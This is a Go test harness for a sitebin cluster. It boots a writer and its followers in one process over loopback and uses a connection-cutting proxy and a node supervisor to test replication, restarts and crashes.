//go:build ee

package cluster

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"maps"
	"math/rand/v2"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/ittrail/sitebin.io/ee/account"
	"github.com/ittrail/sitebin.io/ee/cluster/internal/edge"
	"github.com/ittrail/sitebin.io/ee/cluster/internal/featured"
	"github.com/ittrail/sitebin.io/ee/cluster/repl"
	"github.com/ittrail/sitebin.io/ee/cluster/units"
	"github.com/ittrail/sitebin.io/ee/ownership"
	"github.com/ittrail/sitebin.io/internal/analytics"
	"github.com/ittrail/sitebin.io/internal/auth"
	"github.com/ittrail/sitebin.io/internal/config"
	"github.com/ittrail/sitebin.io/internal/ext"
	"github.com/ittrail/sitebin.io/internal/httpapi"
	"github.com/ittrail/sitebin.io/internal/provenance"
	"github.com/ittrail/sitebin.io/internal/store"
	"github.com/ittrail/sitebin.io/internal/storetest"
	"github.com/ittrail/sitebin.io/web"
)

// In-process clusters: a writer and its followers in one process, each
// through the real Boot on its own loopback port and folder, the real wire
// between them, and the core's API with its serving gate on every node. They
// show, end to end, that a follower ends equal to its writer and is never
// looser than it while it gets there. The applier's own tests prove its
// orders step by step; these are the smoke tests over the real wire.

// The domains of every node's API: a view domain of its own, so the view
// apex exists, as on the hosted instance.
const (
	rigBase = "sitebin.example"
	rigView = "sites.example"
)

// bootMax bounds one Boot in bootNode, generously: a follower's Boot syncs
// three units from the writer, which takes seconds even on a loaded run.
const bootMax = 5 * time.Minute

// rig tunes bootCluster.
type rig struct {
	writer     func(*repl.WriterOptions)   // the writer's replication options
	follower   func(*repl.FollowerOptions) // every follower's
	fnow       func() time.Time            // the followers' clock; time.Now when nil
	version    string                      // every node's release version; "" (unknown, never promotable) when empty
	over       map[string]string           // every node's API environment, over nodeAPI's
	staleAfter time.Duration               // the followers' Options.StaleAfter; the default when 0
	// followerOpts, when set, edits every follower's Options last (its
	// poll period, a test hook); writerOpts the writer's (its clock, the
	// test hold).
	followerOpts func(*Options)
	writerOpts   func(*Options)
	// kits gives every node a nodeKit, which carries over its restarts
	// (members): its own clock, intake port, statistics tap, mailer, log
	// and health address, the cluster's project record, and a cutProxy in
	// front of its cluster listener, whose address the state lists for it.
	kits bool
}

func (r rig) writerOptions() Options {
	o := Options{PollEvery: 500 * time.Millisecond, tuneWriter: r.writer, Version: r.version}
	if r.writerOpts != nil {
		r.writerOpts(&o)
	}
	return o
}

func (r rig) followerOptions() Options {
	o := Options{PollEvery: time.Second, Now: r.fnow, tuneFollower: r.follower, Version: r.version, StaleAfter: r.staleAfter}
	if r.followerOpts != nil {
		r.followerOpts(&o)
	}
	return o
}

// bootNode starts the node in dir through the real Boot, listening on addr,
// with its health listener on an address picked beforehand (Boot refuses
// :0), waits until both listeners are bound (Boot returns before they are),
// and stops it at cleanup. Its log, debug lines included, is kept, and so
// are the options it booted with, for a restart.
func bootNode(t *testing.T, dir, addr string, o Options) *testNode {
	t.Helper()
	return bootNodeAt(t, bootSpec{dir: dir, listen: addr, address: addr, health: freeAddr(t), logs: &syncBuf{}}, o)
}

// bootSpec is where a node boots: its folder, the address its cluster
// listener binds, the address it reports (the one the state lists), its
// health address and the log its lines go to.
type bootSpec struct {
	dir, listen, address, health string
	logs                         *syncBuf
}

// bootNodeAt is bootNode on spec.
func bootNodeAt(t *testing.T, spec bootSpec, o Options) *testNode {
	t.Helper()
	ctx, cancel := context.WithCancel(context.Background())
	// A follower whose writer is gone waits in Boot (syncBootstrap) until
	// ctx ends: bootMax ends it, so the test fails with the logs instead of
	// hanging until the whole run's timeout.
	watchdog := time.AfterFunc(bootMax, cancel)
	tn, err := bootIn(ctx, cancel, spec, o, watchdog)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(tn.stop)
	return tn
}

// bootIn boots the node of spec through the real Boot on ctx, which is its
// run, and waits until both its listeners are bound. A watchdog that fired
// before Boot returned (it cancels ctx) is an error of its own. On an error
// nothing of the node runs any more, and the error carries its log.
func bootIn(ctx context.Context, cancel context.CancelFunc, spec bootSpec, o Options, watchdog *time.Timer) (*testNode, error) {
	booted := o
	logs := spec.logs
	o.Logger = slog.New(slog.NewTextHandler(logs, &slog.HandlerOptions{Level: slog.LevelDebug}))
	bound, healthBound := make(chan struct{}), make(chan struct{})
	var once, healthOnce sync.Once
	o.OnListen = func(net.Addr) { once.Do(func() { close(bound) }) }
	o.OnHealthListen = func(net.Addr) { healthOnce.Do(func() { close(healthBound) }) }
	n, err := Boot(ctx, spec.dir, envOf(map[string]string{"SITEBIN_CLUSTER_LISTEN": spec.listen, "SITEBIN_CLUSTER_ADDRESS": spec.address,
		"SITEBIN_CLUSTER_HEALTH_LISTEN": spec.health}), o)
	if watchdog != nil && !watchdog.Stop() {
		cancel()
		if n != nil {
			<-n.Done()
		}
		return nil, fmt.Errorf("Boot did not return within %v (= %v, %v)\nlog:\n%s", bootMax, n, err, tail(logs.String()))
	}
	if err != nil || n == nil {
		cancel()
		return nil, fmt.Errorf("Boot = %v, %v\nlog:\n%s", n, err, tail(logs.String()))
	}
	tn := &testNode{dir: spec.dir, addr: spec.address, listen: spec.listen, node: n, cancel: cancel, logs: logs, health: spec.health, opts: booted}
	tn.stop = func() { cancel(); <-n.Done() }
	for _, l := range []struct {
		what string
		c    chan struct{}
	}{{"cluster", bound}, {"health", healthBound}} {
		select {
		case <-l.c:
		case <-time.After(30 * time.Second):
			tn.stop()
			return nil, fmt.Errorf("the %s listener of %s was never bound\nlog:\n%s", l.what, n.Self().Name, tail(logs.String()))
		}
	}
	return tn, nil
}

// bootCluster boots a writer and `followers` followers, each through the
// real Boot on a port picked beforehand. The writer is initialised, filled
// by featured.Build with every change marked in its journal, and handed the
// stores' locks; each follower joins with a token and boots, which syncs the
// instance secret, the CA key and the cluster id before it returns. Every
// node gets the core's API over its store (the writer's, or a follower-mode
// store), handed the node for its serving gate, with forwarding enabled,
// and an Edge in front of it (setAPI). The writer is wired as serve() and
// the provider wire it (serveWriter): its intake reaches its own Edge on a
// PROXY-reading loopback port, and its hits routes reach its API. A
// follower's serving switch is off, as a join leaves it.
func bootCluster(t *testing.T, followers int, tune ...func(*rig)) (w *testNode, fs []*testNode, wroot *featured.Root) {
	t.Helper()
	var r rig
	for _, fn := range tune {
		fn(&r)
	}
	var projects *projectLog
	if r.kits {
		projects = &projectLog{running: map[string]bool{}}
	}
	wdir, waddr := t.TempDir(), freeAddr(t)
	wspec, wk := r.spec(t, "node-w", wdir, waddr, projects)
	if _, err := Init(wdir, InitOptions{Name: "node-w", Address: wspec.address, Now: time.Now()}); err != nil {
		t.Fatal(err)
	}
	in := newIntakeSwitch(t)
	if wk != nil {
		in = wk.intake
	}
	wo := r.writerOptions()
	wo.caddyDial = in.dial
	wk.options(&wo)
	w = bootNodeAt(t, wspec, wo)
	w.intake, w.kit = in, wk
	if wk != nil {
		w.hits = wk.hits
	}
	// A failing test whose writer ended on its own (before the cleanup
	// stops it) gets the writer's log, which says why. With kits, the
	// writer ends when its role changes, and members logs every node.
	if !r.kits {
		t.Cleanup(func() {
			select {
			case <-w.node.Done():
				if t.Failed() {
					t.Logf("node-w ended before the test did; its log:\n%s", tail(w.logs.String()))
				}
			default:
			}
		})
	}
	wroot = featured.Build(t, wdir, featured.Options{Observe: w.node.Journal().Mark, NoCluster: true})
	w.node.AttachLocks(repl.NewLocks(wroot.Store.ReadUnit, wroot.Accounts.WithLock, wroot.Owner.WithLock))
	serveWriter(t, w, wroot.Store, r.over)
	for i := range followers {
		name := fmt.Sprintf("node-f%d", i+1)
		dir, addr := t.TempDir(), freeAddr(t)
		spec, k := r.spec(t, name, dir, addr, projects)
		if _, err := Join(context.Background(), dir, joinCfg(w, newToken(t, w), name, spec.address), ""); err != nil {
			t.Fatalf("join %s: %v", name, err)
		}
		fo := r.followerOptions()
		k.options(&fo)
		f := bootNodeAt(t, spec, fo)
		f.kit = k
		st, err := store.NewFollower(dir, rigBase, 64<<20, 1000)
		if err != nil {
			t.Fatal(err)
		}
		setAPI(t, f, st, r.over)
		fs = append(fs, f)
	}
	return w, fs, wroot
}

// spec is where the node name boots in dir, its cluster listener on
// listen. With kits, the node gets its kit, and the address the state lists
// is its proxy's; nil without.
func (r rig) spec(t *testing.T, name, dir, listen string, projects *projectLog) (bootSpec, *nodeKit) {
	t.Helper()
	spec := bootSpec{dir: dir, listen: listen, address: listen, health: freeAddr(t), logs: &syncBuf{}}
	if !r.kits {
		return spec, nil
	}
	k := &nodeKit{name: name, dir: dir, clk: &offsetClock{}, intake: newIntakeSwitch(t), hits: &hitsTap{}, mail: &fakeMailer{},
		proxy: newCutProxy(t, listen), projects: projects, spec: spec}
	k.spec.address = k.proxy.addr()
	return k.spec, k
}

// nodeKit is what carries over a node's restarts in the rig (rig.kits),
// as a host keeps it across its sitebin's restarts: its clock, its intake
// port (its Caddy) and statistics tap, its mailer, its log, its folder and
// addresses (spec), the cutProxy in front of its cluster listener, and the
// cluster's record of who runs the container projects.
type nodeKit struct {
	name, dir string
	clk       *offsetClock
	intake    *intakeSwitch
	hits      *hitsTap
	mail      *fakeMailer
	proxy     *cutProxy
	projects  *projectLog
	spec      bootSpec
}

// options gives o the kit's clock, unless the test gave it one, its intake
// port, which the node's intake dials in either role, and the container
// steps of Boot, which record what the provider's would do: a waiting
// writer start and a set-aside stop this node's projects, and the wait
// marks them to start again at the next writer start. A nil kit changes
// nothing.
func (k *nodeKit) options(o *Options) {
	if k == nil {
		return
	}
	if o.Now == nil {
		o.Now = k.clk.Now
	}
	o.caddyDial = k.intake.dial
	o.OnPending = func(context.Context) error {
		if err := MarkStartContainers(k.dir); err != nil {
			return err
		}
		k.projects.stop(k.name)
		return nil
	}
	o.BeforeSetAside = func(context.Context) error {
		k.projects.stop(k.name)
		return nil
	}
}

// projectLog records which nodes run the cluster's container projects, as
// the rig's container hooks start and stop them, and every start while
// another node still ran them.
type projectLog struct {
	mu      sync.Mutex
	running map[string]bool
	overlap []string
}

func (p *projectLog) start(name string) {
	p.mu.Lock()
	defer p.mu.Unlock()
	for other, on := range p.running {
		if on && other != name {
			p.overlap = append(p.overlap, name+" started the projects while "+other+" ran them")
		}
	}
	p.running[name] = true
}

func (p *projectLog) stop(name string) {
	p.mu.Lock()
	defer p.mu.Unlock()
	p.running[name] = false
}

// runningOn is the nodes that run the projects now, sorted.
func (p *projectLog) runningOn() []string {
	p.mu.Lock()
	defer p.mu.Unlock()
	var out []string
	for name, on := range p.running {
		if on {
			out = append(out, name)
		}
	}
	slices.Sort(out)
	return out
}

// overlaps is every start while another node ran the projects.
func (p *projectLog) overlaps() []string {
	p.mu.Lock()
	defer p.mu.Unlock()
	return slices.Clone(p.overlap)
}

// cutProxy passes TCP through to a node's cluster listener, so that a test
// can take the node off the network the way a killed process or a
// partition does: while it refuses for any reason, every open connection
// is closed and a new one is closed as it comes.
type cutProxy struct {
	ln net.Listener
	to string
	wg sync.WaitGroup

	mu       sync.Mutex
	refusing map[string]bool
	conns    map[net.Conn]bool
}

func newCutProxy(t *testing.T, to string) *cutProxy {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	p := &cutProxy{ln: ln, to: to, refusing: map[string]bool{}, conns: map[net.Conn]bool{}}
	p.wg.Add(1)
	go p.serve()
	t.Cleanup(func() {
		ln.Close()
		p.refuse("closed", true)
		p.wg.Wait()
	})
	return p
}

func (p *cutProxy) addr() string { return p.ln.Addr().String() }

func (p *cutProxy) serve() {
	defer p.wg.Done()
	for {
		c, err := p.ln.Accept()
		if err != nil {
			return
		}
		p.wg.Add(1)
		go p.pass(c)
	}
}

// pass relays c to the node's listener until either side ends, then closes
// both.
func (p *cutProxy) pass(c net.Conn) {
	defer p.wg.Done()
	if !p.track(c) {
		return
	}
	defer p.untrack(c)
	d := net.Dialer{Timeout: 5 * time.Second}
	u, err := d.Dial("tcp", p.to)
	if err != nil {
		return
	}
	if !p.track(u) {
		return
	}
	defer p.untrack(u)
	ended := make(chan struct{}, 2)
	go func() { io.Copy(u, c); ended <- struct{}{} }()
	go func() { io.Copy(c, u); ended <- struct{}{} }()
	<-ended
	c.Close()
	u.Close()
	<-ended
}

// track keeps c open until the proxy refuses; false (c closed) when it
// refuses now.
func (p *cutProxy) track(c net.Conn) bool {
	p.mu.Lock()
	defer p.mu.Unlock()
	if len(p.refusing) > 0 {
		c.Close()
		return false
	}
	p.conns[c] = true
	return true
}

func (p *cutProxy) untrack(c net.Conn) {
	p.mu.Lock()
	delete(p.conns, c)
	p.mu.Unlock()
	c.Close()
}

// refuse makes the proxy refuse for why, closing every open connection,
// or no longer for why.
func (p *cutProxy) refuse(why string, on bool) {
	p.mu.Lock()
	defer p.mu.Unlock()
	if !on {
		delete(p.refusing, why)
		return
	}
	p.refusing[why] = true
	for c := range p.conns {
		c.Close()
	}
}

// drop closes every open connection, and takes new ones as before.
func (p *cutProxy) drop() {
	p.mu.Lock()
	defer p.mu.Unlock()
	for c := range p.conns {
		c.Close()
	}
}

// serveWriter wires the writer w as the provider's Init and serve() do: its
// intake takes forwards (AttachForward), it gets its API over st (setAPI),
// and its hits and salt routes hand to that API (AttachHits, through w.hits,
// which records every batch). A restarted writer is wired again the same
// way; its intake port and its hits tap carry over from the node it
// replaces.
func serveWriter(t *testing.T, w *testNode, st *store.Store, over map[string]string) {
	t.Helper()
	w.node.AttachForward()
	if w.hits == nil {
		w.hits = &hitsTap{}
	}
	setAPI(t, w, st, over)
	w.node.AttachHits(w.hits)
}

// intakeSwitch is what a writer's loopback intake port serves in the rig:
// the writer's Edge of the moment (setAPI), behind edge.Listen's PROXY
// reader, which the writer's intake dials (Options.caddyDial). Without an
// Edge it drops the connection, as a stopped Caddy would. served counts the
// requests that reached the Edge.
type intakeSwitch struct {
	addr   string
	e      atomic.Pointer[edge.Edge]
	served atomic.Int64
}

func newIntakeSwitch(t *testing.T) *intakeSwitch {
	s := &intakeSwitch{}
	s.addr = edge.Listen(t, s)
	return s
}

func (s *intakeSwitch) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	e := s.e.Load()
	if e == nil {
		panic(http.ErrAbortHandler)
	}
	s.served.Add(1)
	e.ServeHTTP(w, r)
}

func (s *intakeSwitch) dial(ctx context.Context) (net.Conn, error) {
	d := net.Dialer{Timeout: 5 * time.Second}
	return d.DialContext(ctx, "tcp", s.addr)
}

// hitsTap is the writer's statistics host in the rig (ext.HitsHost), as
// serve()'s extHost is: the AcceptHits and WriterSalt of the API setAPI
// gave the writer last. It records every batch it is handed. While it
// holds, it takes a batch and applies it only at release, as a slow writer
// would.
type hitsTap struct {
	api atomic.Pointer[httpapi.API]

	mu      sync.Mutex
	batches []tappedBatch
	hold    bool
	held    []tappedBatch
}

type tappedBatch struct {
	peer string
	body []byte
}

var _ ext.HitsHost = (*hitsTap)(nil)

func (h *hitsTap) AcceptHits(peer string, b []byte) error {
	api := h.api.Load()
	if api == nil {
		return errors.New("test: the writer has no API yet")
	}
	tb := tappedBatch{peer, bytes.Clone(b)}
	h.mu.Lock()
	h.batches = append(h.batches, tb)
	if h.hold {
		h.held = append(h.held, tb)
		h.mu.Unlock()
		return nil
	}
	h.mu.Unlock()
	return api.AcceptHits(peer, b)
}

func (h *hitsTap) Salt(date string) ([]byte, error) {
	api := h.api.Load()
	if api == nil {
		return nil, errors.New("test: the writer has no API yet")
	}
	return api.WriterSalt(date)
}

// holdBatches makes the tap keep every batch from now on, unapplied.
func (h *hitsTap) holdBatches() {
	h.mu.Lock()
	defer h.mu.Unlock()
	h.hold = true
}

// release applies the batches held, in order, and the next ones at once
// again.
func (h *hitsTap) release(t *testing.T) {
	t.Helper()
	h.mu.Lock()
	held := h.held
	h.hold, h.held = false, nil
	h.mu.Unlock()
	for _, b := range held {
		if err := h.api.Load().AcceptHits(b.peer, b.body); err != nil {
			t.Fatalf("applying a held batch: %v", err)
		}
	}
}

// recorded is every batch the tap was handed so far.
func (h *hitsTap) recorded() []tappedBatch {
	h.mu.Lock()
	defer h.mu.Unlock()
	return slices.Clone(h.batches)
}

// nodeAPI is the core's API as serve() builds it on n: over st, with the
// node's own .secret (a follower's is the writer's, replicated), a
// follower's salts and day summaries read-only, the node handed to the
// serving gate, and forwarding enabled, as serve() enables it once the
// cluster Caddyfile runs. The node's edge is ready
// from then on, as serve() says once its Caddy listens (awaitEdge): the
// Edge in front stands in for that Caddy. over changes the environment.
func nodeAPI(t *testing.T, n *testNode, st *store.Store, over map[string]string) (*httpapi.API, config.Config) {
	t.Helper()
	api, cfg, err := buildAPI(n, st, over)
	if err != nil {
		t.Fatal(err)
	}
	n.node.EdgeReady()
	return api, cfg
}

// buildAPI is nodeAPI, answering its error.
func buildAPI(n *testNode, st *store.Store, over map[string]string) (*httpapi.API, config.Config, error) {
	vars := map[string]string{
		"SITEBIN_BASE_DOMAIN":   rigBase,
		"SITEBIN_VIEW_DOMAIN":   rigView,
		"SITEBIN_HTTP_ONLY":     "true",
		"SITEBIN_DATA_DIR":      n.dir,
		"SITEBIN_ABUSE_CONTACT": "abuse@sitebin.example",
		"SITEBIN_GIT_ENABLED":   "false",
	}
	maps.Copy(vars, over)
	cfg, err := config.Load(envOf(vars))
	if err != nil {
		return nil, config.Config{}, err
	}
	secret, err := auth.LoadSecret(filepath.Join(n.dir, SecretFile))
	if err != nil {
		return nil, config.Config{}, err
	}
	api, err := httpapi.New(cfg, st, secret, web.Assets)
	if err != nil {
		return nil, config.Config{}, err
	}
	if st.Follower() {
		api.AnalyticsSalts().SetReadOnly(st.Follower)
		api.AnalyticsEngine().SetReadOnly(st.Follower)
	}
	api.SetCluster(n.node)
	api.EnableForwarding()
	return api, cfg, nil
}

// setAPI gives n its API, the API's two handlers and an Edge in front of
// them: Caddy's routing, in HTTPS mode so its HSTS is there, reaching n's
// apps. The writer's intake port serves the new Edge from now on, and its
// hits tap hands to the new API. A follower's API runs its hits queue until
// cleanup, as serve() runs it (RunHits).
func setAPI(t *testing.T, n *testNode, st *store.Store, over map[string]string) {
	t.Helper()
	if err := attachAPI(n, st, over); err != nil {
		t.Fatal(err)
	}
	if stop := n.stopHits; stop != nil {
		t.Cleanup(stop)
	}
}

// attachAPI is setAPI, answering its error; a follower's hits queue takes
// hits once it returned, and runs until n.stopHits, which waits for it.
func attachAPI(n *testNode, st *store.Store, over map[string]string) error {
	api, cfg, err := buildAPI(n, st, over)
	if err != nil {
		return err
	}
	n.st, n.api, n.cfg = st, api, cfg
	n.public, n.internal = n.api.Public(), n.api.Internal()
	if n.apps == nil {
		n.apps = map[string]http.Handler{}
	}
	ecfg := n.cfg
	ecfg.HTTPOnly = false
	n.edge = &edge.Edge{API: n.api, Cfg: ecfg, Apps: n.apps}
	if n.intake != nil {
		n.intake.e.Store(n.edge)
	}
	if n.hits != nil {
		n.hits.api.Store(n.api)
	}
	n.stopHits = nil
	if st.Follower() {
		if n.stopHits, err = runHits(api); err != nil {
			return err
		}
	}
	// Ready from here on: the intake port reaches the new Edge, as
	// serve() says EdgeReady once its Caddy listens.
	n.node.EdgeReady()
	return nil
}

// hitsStartMax bounds the start of a follower's hits queue, generously.
const hitsStartMax = 30 * time.Second

// runHits runs a follower's hits queue until stop, which waits for it, and
// returns once the queue takes hits. A hit that comes before that is dropped,
// by design, and on a busy machine the queue's goroutine can start later
// than a test's first visit.
func runHits(api *httpapi.API) (stop func(), err error) {
	ctx, cancel := context.WithCancel(context.Background())
	waited := &waitedCtx{Context: ctx, asked: make(chan struct{})}
	done := make(chan struct{})
	go func() { defer close(done); api.RunHits(waited) }()
	stop = func() { cancel(); <-done }
	select {
	case <-waited.asked:
		return stop, nil
	case <-done:
		cancel()
		return nil, errors.New("test: the follower's API has no hits queue to run")
	case <-time.After(hitsStartMax):
		stop()
		return nil, fmt.Errorf("test: the follower's hits queue did not start within %v", hitsStartMax)
	}
}

// waitedCtx says when its Done is first asked for: the hits queue takes hits
// before it waits on its context (TestRunTakesHitsBeforeItWaits, in httpapi).
type waitedCtx struct {
	context.Context
	once  sync.Once
	asked chan struct{}
}

func (c *waitedCtx) Done() <-chan struct{} {
	c.once.Do(func() { close(c.asked) })
	return c.Context.Done()
}

// rewire points the featured stores' observers at w's journal and hands w
// their locks, as a writer's start does: after a restart, the journal is a
// new one.
func rewire(w *testNode, root *featured.Root) {
	mark := w.node.Journal().Mark
	root.Store.OnUnitChanged(mark)
	root.Accounts.OnChange(mark)
	root.Owner.OnChange(mark)
	w.node.AttachLocks(repl.NewLocks(root.Store.ReadUnit, root.Accounts.WithLock, root.Owner.WithLock))
}

// --- members: nodes that change their role -------------------------------------

// members runs the nodes of a rig cluster (bootMembers) as a process
// supervisor runs sitebin on each host: a node whose run ends in its role
// (a role change) boots again in its folder with the same options and is
// wired for the role it starts in, as the provider's Init wires it; and a
// test stops, starts, restarts or crashes a node by name. The first
// writer's stores are featured's; every later writer start opens its own
// over its folder, as a new process does.
type members struct {
	t        *testing.T
	over     map[string]string
	projects *projectLog
	root     *featured.Root
	byName   map[string]*rigMember
	names    []string // node-w first
	ctx      context.Context
	cancel   context.CancelFunc
	wg       sync.WaitGroup
}

// rigMember is one node of members and its supervisor's state.
type rigMember struct {
	c    *members
	name string
	kit  *nodeKit
	opts Options
	asks chan memberAsk

	mu     sync.Mutex
	cur    *testNode // the node running now; nil while it is down or booting
	boots  int       // the boots wired so far, the first included
	failed string    // why the supervisor gave up
}

// memberAsk is a test's ask of a node's supervisor; down is closed once
// the node is down (or, for askStart, once the supervisor took the ask).
type memberAsk struct {
	kind askKind
	down chan struct{}
}

func (a memberAsk) taken() {
	if a.down != nil {
		close(a.down)
	}
}

type askKind int

const (
	// askRestart closes the node's API, as a host's shutdown drains it,
	// ends its run and boots it again.
	askRestart askKind = iota
	// askCrash is a killed process: every connection to the node is cut
	// first, then its run ends, and it boots again.
	askCrash
	// askStop is askRestart that stays down until the next ask.
	askStop
	askStart
)

// stopMax bounds how long a node's run may take to end, and how long a
// test's ask waits for its supervisor.
const stopMax = time.Minute

// bootMembers boots bootCluster's cluster with kits, wires each node as the
// provider's Init does (the writer's demotion, its handover hooks over its
// core store and its projects; every node's intake and mailer), and
// supervises every node until cleanup.
func bootMembers(t *testing.T, followers int, tune ...func(*rig)) *members {
	t.Helper()
	tune = append(tune, func(r *rig) { r.kits = true })
	var r rig
	for _, fn := range tune {
		fn(&r)
	}
	w, fs, root := bootCluster(t, followers, tune...)
	c := &members{t: t, over: r.over, projects: w.kit.projects, root: root, byName: map[string]*rigMember{}}
	c.ctx, c.cancel = context.WithCancel(context.Background())
	t.Cleanup(c.close)
	for _, n := range append([]*testNode{w}, fs...) {
		m := &rigMember{c: c, name: n.node.Self().Name, kit: n.kit, opts: n.opts, asks: make(chan memberAsk)}
		c.byName[m.name] = m
		c.names = append(c.names, m.name)
		if n.node.Follower() {
			c.wireFollower(m, n)
		} else if err := c.wireWriter(m, n, root.Store); err != nil {
			t.Fatal(err)
		}
		m.set(n)
	}
	for _, name := range c.names {
		m := c.byName[name]
		c.wg.Add(1)
		go m.run(m.node())
	}
	return c
}

// close ends every supervisor, then every node and API still running.
func (c *members) close() {
	if c.t.Failed() {
		c.t.Logf("every node's log:\n%s", c.logs())
	}
	c.cancel()
	ended := make(chan struct{})
	go func() { c.wg.Wait(); close(ended) }()
	select {
	case <-ended:
	case <-time.After(2 * stopMax):
		c.t.Errorf("the supervisors did not end within %s", 2*stopMax)
		return
	}
	for _, name := range c.names {
		m := c.byName[name]
		if n := m.node(); n != nil {
			m.closeAPI(n)
			n.stop()
		}
	}
}

// node is the node running as name now; nil while it is down or booting.
func (c *members) node(name string) *testNode { return c.byName[name].node() }

func (m *rigMember) node() *testNode {
	m.mu.Lock()
	defer m.mu.Unlock()
	return m.cur
}

// set makes n the node running as m; nil while it is down.
func (m *rigMember) set(n *testNode) {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.cur = n
	if n != nil {
		m.boots++
	}
}

// bootCount is how many boots of m were wired so far.
func (c *members) bootCount(name string) int {
	m := c.byName[name]
	m.mu.Lock()
	defer m.mu.Unlock()
	return m.boots
}

// up waits up to d until name runs a boot later than its boot number
// after, and answers that node.
func (c *members) up(t *testing.T, name string, after int, d time.Duration) *testNode {
	t.Helper()
	var n *testNode
	c.settle(t, d, func() string {
		if n = c.node(name); n == nil || c.bootCount(name) <= after {
			return name + " is not up again"
		}
		return ""
	})
	return n
}

// crash, restart, stop and start ask name's supervisor, and wait until it
// took the ask: the node is down (crash, restart, stop), or its boot began
// (start).
func (c *members) crash(t *testing.T, name string)   { t.Helper(); c.ask(t, name, askCrash) }
func (c *members) restart(t *testing.T, name string) { t.Helper(); c.ask(t, name, askRestart) }
func (c *members) stop(t *testing.T, name string)    { t.Helper(); c.ask(t, name, askStop) }
func (c *members) start(t *testing.T, name string)   { t.Helper(); c.ask(t, name, askStart) }

func (c *members) ask(t *testing.T, name string, kind askKind) {
	t.Helper()
	m := c.byName[name]
	a := memberAsk{kind: kind, down: make(chan struct{})}
	select {
	case m.asks <- a:
	case <-time.After(stopMax):
		t.Fatalf("%s's supervisor took no ask within %s (it is booting)\n%s", name, stopMax, c.logs())
	}
	select {
	case <-a.down:
	case <-time.After(stopMax):
		t.Fatalf("%s did not go down within %s\n%s", name, stopMax, c.logs())
	}
}

// settle waits up to d until cond answers "", failing at once when a
// supervisor gave up, and with cond's last answer and every node's log
// once d passed.
func (c *members) settle(t *testing.T, d time.Duration, cond func() string) {
	t.Helper()
	deadline := time.Now().Add(d)
	for {
		for _, name := range c.names {
			m := c.byName[name]
			m.mu.Lock()
			failed := m.failed
			m.mu.Unlock()
			if failed != "" {
				t.Fatalf("%s's supervisor gave up: %s", name, failed)
			}
		}
		why := cond()
		if why == "" {
			return
		}
		if time.Now().After(deadline) {
			t.Fatalf("the cluster did not settle within %s: %s\n%s", d, why, c.logs())
		}
		time.Sleep(50 * time.Millisecond)
	}
}

// logs is the end of every node's log, for a failure.
func (c *members) logs() string {
	var b strings.Builder
	for _, name := range c.names {
		fmt.Fprintf(&b, "--- %s's log:\n%s\n", name, tail(c.byName[name].kit.spec.logs.String()))
	}
	return b.String()
}

// run is m's supervisor, from its first node n on.
func (m *rigMember) run(n *testNode) {
	defer m.c.wg.Done()
	for {
		var a memberAsk
		select {
		case <-m.c.ctx.Done():
			return
		case <-n.node.Ended():
			a.kind = askRestart
		case a = <-m.asks:
		}
		if a.kind == askStart {
			a.taken()
			continue
		}
		if !m.takeDown(n, a.kind) {
			return
		}
		a.taken()
		if a.kind == askStop {
			select {
			case <-m.c.ctx.Done():
				return
			case next := <-m.asks:
				next.taken()
			}
		}
		if n = m.boot(); n == nil {
			return
		}
	}
}

// takeDown ends n's run. A crash cuts every connection to it first, as a
// killed process's are, and its API goes with the run; otherwise the API
// is closed first, as the host's shutdown drains it. false: the run did
// not end in time, and the supervisor gave up.
func (m *rigMember) takeDown(n *testNode, kind askKind) bool {
	m.mu.Lock()
	m.cur = nil
	m.mu.Unlock()
	if kind == askCrash {
		m.kit.proxy.refuse("down", true)
	} else {
		m.closeAPI(n)
	}
	n.cancel()
	select {
	case <-n.node.Done():
	case <-time.After(stopMax):
		m.fail(fmt.Sprintf("its run did not end within %s", stopMax))
		return false
	}
	if kind == askCrash {
		m.closeAPI(n)
		m.kit.proxy.refuse("down", false)
	}
	return true
}

// closeAPI takes n's API out of service: the intake port no longer
// reaches its Edge (a stopped Caddy), and a follower's hits queue ends.
func (m *rigMember) closeAPI(n *testNode) {
	if n.intake != nil {
		n.intake.e.CompareAndSwap(n.edge, nil)
	}
	if n.stopHits != nil {
		n.stopHits()
	}
}

// boot boots m again with the options it first booted with and wires it;
// nil when the cluster closed meanwhile or the supervisor gave up.
func (m *rigMember) boot() *testNode {
	ctx, cancel := context.WithCancel(m.c.ctx)
	n, err := bootIn(ctx, cancel, m.kit.spec, m.opts, nil)
	if err != nil {
		if m.c.ctx.Err() == nil {
			m.fail("its boot failed: " + err.Error())
		}
		return nil
	}
	if err := m.c.wire(m, n); err != nil {
		m.closeAPI(n)
		n.stop()
		m.fail("its wiring failed: " + err.Error())
		return nil
	}
	m.set(n)
	return n
}

// fail records why m's supervisor gave up, and fails the test.
func (m *rigMember) fail(why string) {
	m.mu.Lock()
	m.failed = why
	m.mu.Unlock()
	m.c.t.Errorf("%s's supervisor gives up: %s\nlog:\n%s", m.name, why, tail(m.kit.spec.logs.String()))
}

// wire wires n for the role it started in, as the provider's Init and
// serve() do. A writer opens its stores over its folder, journaled into
// its journal, and hands the replication routes their locks.
func (c *members) wire(m *rigMember, n *testNode) error {
	n.kit = m.kit
	if n.node.Follower() {
		st, err := store.NewFollower(n.dir, rigBase, 64<<20, 1000)
		if err != nil {
			return err
		}
		if err := attachAPI(n, st, c.over); err != nil {
			return err
		}
		c.wireFollower(m, n)
		return nil
	}
	st, err := store.New(n.dir, rigBase, 64<<20, 1000)
	if err != nil {
		return err
	}
	st.SetDomainVerifier(store.TrustingVerifier{}, rigBase)
	acc, err := account.New(n.dir)
	if err != nil {
		return err
	}
	own, err := ownership.New(n.dir)
	if err != nil {
		return err
	}
	mark := n.node.Journal().Mark
	st.OnUnitChanged(mark)
	acc.OnChange(mark)
	own.OnChange(mark)
	n.node.AttachLocks(repl.NewLocks(st.ReadUnit, acc.WithLock, own.WithLock))
	n.intake, n.hits = m.kit.intake, m.kit.hits
	n.node.AttachForward()
	if err := attachAPI(n, st, c.over); err != nil {
		return err
	}
	n.node.AttachHits(n.hits)
	return c.wireWriter(m, n, st)
}

